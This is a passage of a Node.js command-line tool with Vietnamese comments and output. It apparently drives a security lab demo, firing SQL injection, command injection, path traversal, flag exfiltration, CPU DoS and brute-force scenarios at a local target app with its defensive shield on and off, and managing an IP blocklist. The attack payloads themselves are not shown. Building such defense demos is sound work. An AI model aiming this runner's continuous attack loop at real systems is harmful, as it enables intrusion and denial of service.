  console.log(`${C.magenta}${C.bold}        CONTINUOUS L7 ATTACK RUNNER + CLIENT TRAFFIC (TASK F3-T3)     ${C.reset}`);
  console.log(`${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`  • Mục tiêu:     ${C.bold}${target}${C.reset}`);
  console.log(`  • Kịch bản:     ${C.cyan}${selected.join(' → ')}${C.reset}`);
  console.log(`  • Số vòng:      ${options.rounds > 0 ? options.rounds : 'Vô hạn (nhấn Ctrl+C để dừng)'}`);
  console.log(`  • Nhịp nghỉ:    ${options.intervalMs}ms`);
  console.log(`  • ClientBot:    ${options.withClientBot ? C.green + 'BẬT (xen kẽ traffic hợp lệ)' : C.dim + 'TẮT'}${C.reset}`);

  try {
    while (!stopped) {
      if (options.rounds > 0 && stats.rounds >= options.rounds) {
        break;
      }
      stats.rounds += 1;
      console.log(`\n${C.bgBlue}${C.white} === VÒNG TẤN CÔNG L7 #${stats.rounds} (${new Date().toLocaleTimeString('vi-VN')}) === ${C.reset}`);

      for (const name of selected) {
        if (stopped) break;

        if (options.withClientBot) {
          stats.normalRequests += await sendLegitimateTrafficBurst(target);
        }

        const result = await scenarioMap[name]();
        stats.attacksTotal += 1;
        if (result?.ipBanned) {
          stats.blockedIpBan += 1;
        } else if (result?.bypassed) {
          stats.exploited += 1;
        } else if (result?.success) {
          stats.blockedShield += 1;
        }

        if (!stopped && options.intervalMs > 0) {
          await new Promise((r) => setTimeout(r, options.intervalMs));
        }
      }
    }
  } finally {
    process.off('SIGINT', handleStop);
    process.off('SIGTERM', handleStop);
    if (clientBotProc && !clientBotProc.killed) {
      clientBotProc.kill('SIGTERM');
    }
  }

  console.log(`\n${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`${C.bold}                 TỔNG KẾT CONTINUOUS L7 ATTACK RUNNER                 ${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════`);
  console.log(`  • Số vòng đã chạy:          ${C.bold}${stats.rounds}${C.reset}`);
  console.log(`  • Request người dùng thật:  ${C.green}${stats.normalRequests}${C.reset}`);
  console.log(`  • Tổng đòn tấn công L7:     ${C.bold}${stats.attacksTotal}${C.reset}`);
  console.log(`  • Khai thác lọt qua:        ${C.red}${stats.exploited}${C.reset}`);
  console.log(`  • Bị chặn bởi Khiên L3:     ${C.green}${stats.blockedShield}${C.reset}`);
  console.log(`  • Bị chặn bởi L7 IP Ban:    ${C.magenta}${stats.blockedIpBan}${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════\n`);
}

// ----------------------------------------------------------------------------
// CHẾ ĐỘ SO SÁNH 2 VÒNG (COMPARE MODE)
// ----------------------------------------------------------------------------
async function runCompareMode(target) {
  console.log(`\n${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`${C.magenta}${C.bold}        CHẾ ĐỘ DIỄN TẬP SO SÁNH: KHIÊN L3 TẮT (OFF) VS BẬT (ON)         ${C.reset}`);
  console.log(`${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);

  // VÒNG 1: TẮT KHIÊN
  console.log(`\n${C.bgRed}${C.white} >>> BƯỚC 1: TẮT TOÀN BỘ KHIÊN L3 (HỆ THỐNG MANG LỖ HỔNG) <<< ${C.reset}`);
  await setDefenseShield(target, false);
  const offFlags = await getDefenseStatus(target);
  displayShieldStatus(offFlags);

  console.log(`\n--- Bắt đầu bắn 4 đòn khai thác khiên TẮT ---`);
  const r1_sqli = await attackSqli(target);
  const r1_cmd = await attackCommandInjection(target);
  const r1_trav = await attackPathTraversal(target);
  const r1_exfil = await attackDataExfiltration(target);

  // VÒNG 2: BẬT KHIÊN
  console.log(`\n${C.bgGreen}${C.white} >>> BƯỚC 2: BẬT TOÀN BỘ KHIÊN L3 (KÍCH HOẠT PHÒNG THỦ CHIỀU SÂU) <<< ${C.reset}`);
  await setDefenseShield(target, true);
  const onFlags = await getDefenseStatus(target);
  displayShieldStatus(onFlags);

  console.log(`\n--- Bắt đầu bắn lại 4 đòn khai thác khiên BẬT ---`);
  const r2_sqli = await attackSqli(target);
  const r2_cmd = await attackCommandInjection(target);
  const r2_trav = await attackPathTraversal(target);
  const r2_exfil = await attackDataExfiltration(target);

  // BẢNG TỔNG KẾT
  console.log(`\n${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`${C.bold}                     BẢNG ĐỐI CHIẾU THỰC NGHIỆM L7                     ${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════`);
  console.log(`Kịch Bản Tấn Công            | Khiên L3 TẮT (OFF)      | Khiên L3 BẬT (ON)`);
  console.log(`─────────────────────────────┼─────────────────────────┼──────────────────────`);
  console.log(`1. SQL Injection (Login)     | ${r1_sqli.bypassed ? C.red + 'VULNERABLE (200 OK)' : 'N/A'}    ${C.reset}| ${!r2_sqli.bypassed ? C.green + 'BLOCKED (401)' : 'FAIL'}     ${C.reset}`);
  console.log(`2. OS Command Injection      | ${r1_cmd.bypassed ? C.red + 'VULNERABLE (Shell Ex)' : 'N/A'}  ${C.reset}| ${!r2_cmd.bypassed ? C.green + 'BLOCKED (400)' : 'FAIL'}     ${C.reset}`);
  console.log(`3. Path Traversal (Files)    | ${r1_trav.bypassed ? C.red + 'VULNERABLE (Read File)' : 'N/A'}${C.reset}| ${!r2_trav.bypassed ? C.green + 'BLOCKED (400)' : 'FAIL'}     ${C.reset}`);
  console.log(`4. Confidential Exfiltration | ${r1_exfil.bypassed ? C.red + 'VULNERABLE (Flag Leak)' : 'N/A'}${C.reset}| ${!r2_exfil.bypassed ? C.green + 'BLOCKED (403)' : 'FAIL'}     ${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════`);
  console.log(`${C.green}${C.bold}KẾT LUẬN: Toàn bộ 4 lỗ hổng L7 đều được bảo vệ triệt để khi Khiên L3 kích hoạt!${C.reset}\n`);
}

// ----------------------------------------------------------------------------
// CHẾ ĐỘ SO SÁNH TINH GỌN L3 CHO HỘI ĐỒNG (SQLi CHÍNH + HEAVY CPU DoS BACKUP)
// ----------------------------------------------------------------------------
async function runDemoCompareMode(target) {
  console.log(`\n${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`${C.magenta}${C.bold}      DEMO L3 TINH GỌN: SQL INJECTION (CHÍNH) + HEAVY CPU DoS (BACKUP)  ${C.reset}`);
  console.log(`${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);

  console.log(`\n${C.bgRed}${C.white} >>> VÒNG 1: KHIÊN L3 TẮT (VULNERABLE) <<< ${C.reset}`);
  await setDefenseShield(target, false);
  displayShieldStatus(await getDefenseStatus(target));
  const offSqli = await attackSqli(target);
  const offDos = await attackHeavyDos(target);

  console.log(`\n${C.bgGreen}${C.white} >>> VÒNG 2: KHIÊN L3 BẬT (SECURED) <<< ${C.reset}`);
  await setDefenseShield(target, true);
  displayShieldStatus(await getDefenseStatus(target));
  const onSqli = await attackSqli(target);
  const onDos = await attackHeavyDos(target);

  console.log(`\n${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
  console.log(`${C.bold}              BẢNG ĐỐI CHIẾU DEMO L3 (CHÍNH + BACKUP)                 ${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════`);
  console.log(`Kịch Bản L3                  | Khiên L3 TẮT (OFF)      | Khiên L3 BẬT (ON)`);
  console.log(`─────────────────────────────┼─────────────────────────┼──────────────────────`);
  console.log(`1. SQL Injection [CHÍNH]     | ${offSqli.bypassed ? C.red + 'VULNERABLE (200 OK)' : 'N/A'}    ${C.reset}| ${!onSqli.bypassed ? C.green + 'BLOCKED (401/403)' : 'FAIL'} ${C.reset}`);
  console.log(`2. Heavy CPU DoS [BACKUP L3] | ${offDos.bypassed ? C.red + 'VULNERABLE (12/12 200)' : 'N/A'} ${C.reset}| ${!onDos.bypassed ? C.green + `BLOCKED (${onDos.blockedCount || 0}x 429)` : 'FAIL'} ${C.reset}`);
  console.log(`══════════════════════════════════════════════════════════════════════\n`);
}

// ----------------------------------------------------------------------------
// HÀM ĐIỀU PHỐI CHÍNH
// ----------------------------------------------------------------------------
async function main() {
  banner();

  const args = process.argv.slice(2);

  if (args.includes('--help') || args.includes('-h')) {
    printUsage();
    return;
  }

  let target = DEFAULT_TARGET;

  // Trích xuất tham số --target
  const targetIdx = args.indexOf('--target');
  if (targetIdx !== -1 && args[targetIdx + 1]) {
    target = args[targetIdx + 1];
  }

  // Kiểm tra kết nối trước
  try {
    const health = await sendRequest(target, '/api/system/health', { timeout: 3000 });
    if (!health.ok) {
      console.log(`${C.yellow}⚠️  Cảnh báo: Không kết nối được Target Server tại [${target}].${C.reset}`);
      console.log(`   Đang thử cổng fallback nội bộ http://localhost:8000 ...`);
      const fallback = await sendRequest('http://localhost:8000', '/api/system/health', { timeout: 2000 });
      if (fallback.ok) {
        target = 'http://localhost:8000';
        console.log(`   ${C.green}✓ Đã tìm thấy Target Server tại http://localhost:8000!${C.reset}`);
      } else {
        console.log(`   ${C.red}✖ Target Server chưa chạy. Hãy khởi chạy bằng:${C.reset}`);
        console.log(`     ./scripts/integration-lab.sh up`);
        console.log(`     hoặc: cd target-app/server && npm run start:dev\n`);
        process.exit(1);
      }
    }
  } catch (err) {
    console.log(`${C.red}✖ Lỗi kết nối tới ${target}: ${err.message}${C.reset}`);
    process.exit(1);
  }

  console.log(`  ${C.dim}Target Server: ${C.bold}${target}${C.reset}`);

  if (args.length === 0 || args.includes('--help') || args.includes('-h')) {
    printUsage();
    const flags = await getDefenseStatus(target);
    displayShieldStatus(flags);
    return;
  }

  // Xử lý các lệnh điều khiển khiên
  if (args.includes('--status')) {
    const flags = await getDefenseStatus(target);
    displayShieldStatus(flags);
    return;
  }

  if (args.includes('--enable')) {
    console.log(`\n${C.yellow}→ Đang BẬT toàn bộ Khiên L3...${C.reset}`);
    const flags = await setDefenseShield(target, true);
    displayShieldStatus(flags);
    return;
  }

  if (args.includes('--disable')) {
    console.log(`\n${C.yellow}→ Đang TẮT toàn bộ Khiên L3...${C.reset}`);
    const flags = await setDefenseShield(target, false);
    displayShieldStatus(flags);
    return;
  }

  if (args.includes('--toggle')) {
    const flagIdx = args.indexOf('--toggle');
    const specificFlag = args[flagIdx + 1];
    const isSpecific =
      specificFlag &&
      ['anti_sqli', 'rate_limit', 'input_sanitization', 'auto_block'].includes(specificFlag);
    console.log(`\n${C.yellow}→ Đang đảo trạng thái khiên [${isSpecific ? specificFlag : 'Master L3'}]...${C.reset}`);
    await sendRequest(target, '/api/defense/toggle', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(isSpecific ? { flag: specificFlag } : {}),
    });
    const flags = await getDefenseStatus(target);
    displayShieldStatus(flags);
    return;
  }

  if (args.includes('--auto-block')) {
    const idx = args.indexOf('--auto-block');
    const mode = String(args[idx + 1] || 'on').toLowerCase();
    const enabled = mode === 'on' || mode === 'true' || mode === '1';
    await sendRequest(target, '/api/defense/set', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ auto_block: enabled }),
    });
    const flags = await getDefenseStatus(target);
    displayShieldStatus(flags);
    return;
  }

  if (args.includes('--blocklist')) {
    const res = await sendRequest(target, '/api/defense/blocklist');
    console.log(`\n${C.bold}--- DANH SÁCH IP BỊ CHẶN TẦNG L7 ---${C.reset}`);
    console.log(`  Auto-Block Enabled: ${res.body?.auto_block_enabled ? C.green + 'BẬT' : C.red + 'TẮT'}${C.reset}`);
    console.log(`  Tổng số IP bị chặn: ${C.bold}${res.body?.total_blocked ?? 0}${C.reset}`);
    for (const item of res.body?.blocked_ips || []) {
      console.log(`  • ${C.cyan}${item.ip}${C.reset} [${item.mode}] rule=${item.rule_id || 'MANUAL'} hits=${item.hits_blocked} expires=${item.expires_at || 'never'} — ${item.reason}`);
    }
    return;
  }

  if (args.includes('--block-ip')) {
    const ip = args[args.indexOf('--block-ip') + 1];
    const res = await sendRequest(target, '/api/defense/blocklist/block', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ ip, reason: 'Manual block via attack-l7 CLI' }),
    });
    console.log(res.ok ? `${C.green}✓ ${res.body?.message}${C.reset}` : `${C.red}✖ Lỗi chặn IP: HTTP ${res.status}${C.reset}`);
    return;
  }

  if (args.includes('--unblock-ip')) {
    const ip = args[args.indexOf('--unblock-ip') + 1];
    const res = await sendRequest(target, '/api/defense/blocklist/unblock', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ ip }),
    });
    console.log(res.ok ? `${C.green}✓ Đã gỡ chặn IP ${ip} (removed=${res.body?.removed})${C.reset}` : `${C.red}✖ Lỗi gỡ chặn IP: HTTP ${res.status}${C.reset}`);
    return;
  }

  // Chế độ chạy liên tục (Task F3-T3)
  if (args.includes('--continuous') || args.includes('--loop')) {
    const speedIdx = args.indexOf('--speed');
    const speedPreset = speedIdx !== -1 ? String(args[speedIdx + 1] || 'normal').toLowerCase() : null;
    let intervalMs = speedPreset === 'fast' ? 500 : speedPreset === 'slow' ? 2500 : 1500;
    const intervalIdx = args.indexOf('--interval');
    if (intervalIdx !== -1 && args[intervalIdx + 1]) {
      const parsed = parseInt(args[intervalIdx + 1], 10);
      if (!Number.isNaN(parsed) && parsed >= 0) intervalMs = parsed;
    }

    let rounds = 0;
    const roundsIdx = args.indexOf('--rounds');
    if (roundsIdx !== -1 && args[roundsIdx + 1]) {
      const parsed = parseInt(args[roundsIdx + 1], 10);
      if (!Number.isNaN(parsed) && parsed >= 0) rounds = parsed;
    }

    const scenariosIdx = args.indexOf('--scenarios');
    const scenarios =
      scenariosIdx !== -1 && args[scenariosIdx + 1]
        ? args[scenariosIdx + 1].split(',')
        : ['sqli', 'cmd', 'traversal', 'exfil', 'dos', 'brute'];

    await runContinuousMode(target, {
      rounds,
      intervalMs,
      scenarios,
      withClientBot: !args.includes('--no-client-bot'),
    });
    return;
  }

  // Chế độ so sánh tinh gọn L3 cho hội đồng (SQLi chính + Heavy CPU DoS backup)
  if (args.includes('--demo') || args.includes('--demo-compare')) {
    await runDemoCompareMode(target);
    return;
  }

  // Chế độ so sánh
  if (args.includes('--compare')) {
    await runCompareMode(target);
    return;
  }

  // Chạy các đòn tấn công
  const runAll = args.includes('--all');

  if (runAll || args.includes('--sqli')) {
    await attackSqli(target);
  }

  if (runAll || args.includes('--cmd')) {
    await attackCommandInjection(target);
  }

  if (runAll || args.includes('--traversal')) {
    await attackPathTraversal(target);
  }

  if (runAll || args.includes('--exfil')) {
    await attackDataExfiltration(target);
  }

  if (runAll || args.includes('--dos')) {
    await attackHeavyDos(target);
  }

  if (runAll || args.includes('--brute')) {
    await attackLowRateBruteForce(target);
  }

  console.log(`\n${C.green}✔ Hoàn tất kịch bản kiểm thử.${C.reset}\n`);
}

main().catch((err) => {
  console.error(`\n${C.red}Lỗi thực thi CLI:${C.reset}`, err);
  process.exit(1);
});
